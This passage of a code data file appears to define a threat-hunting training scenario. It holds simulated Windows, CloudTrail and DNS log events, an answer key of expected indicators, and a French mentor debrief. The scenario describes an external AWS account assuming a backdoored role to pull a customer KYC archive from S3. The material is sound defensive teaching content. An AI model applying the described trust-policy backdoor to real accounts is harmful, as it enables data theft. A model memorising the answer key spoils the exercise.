        host: 'DC-PAR-01',
        user: 'k.dubois',
        summary: '4624 Logon Type 2 — Poste de garde',
        raw: 'EventID=4624 Account=k.dubois LogonType=2'
      },
      {
        id: 'h2-04',
        timestamp: '21:02:11',
        source: 'CloudTrail',
        host: 'aws-prod',
        user: 'arn:aws:iam::998877665544:root',
        summary: 'AssumeRole -> ProdDataReadRole (cross-account externe)',
        raw: 'eventName=AssumeRole roleArn=arn:aws:iam::491028374651:role/ProdDataReadRole callerAccount=998877665544',
        isMalicious: true
      },
      {
        id: 'h2-05',
        timestamp: '21:05:39',
        source: 'CloudTrail',
        host: 'aws-prod',
        user: 'AssumedRole/ProdDataReadRole',
        summary: 'GetObject s3://bastion-kyc-vault/archive_clients_q2.tar.gz (142 requêtes)',
        raw: 'eventName=GetObject bucket=bastion-kyc-vault key=archive_clients_q2.tar.gz callerAccount=998877665544',
        isMalicious: true
      },
      {
        id: 'h2-06',
        timestamp: '21:40:00',
        source: 'DNS',
        host: 'SRV-WEB-01',
        user: 'www-data',
        summary: 'Query A api.stripe.com',
        raw: 'QName=api.stripe.com QType=A'
      }
    ],
    expectedHost: 'ProdDataReadRole',
    expectedIndicators: ['998877665544', 'ProdDataReadRole', 'bastion-kyc-vault'],
    mentorDebrief:
      'Remarquable chasse Cloud L2 : le backdooring d’une Trust Policy IAM (ajout d’un compte AWS externe 998877665544 sur ProdDataReadRole) est une technique très discrète pour exfiltrer S3 sans créer de nouvel utilisateur IAM.'
  }
];
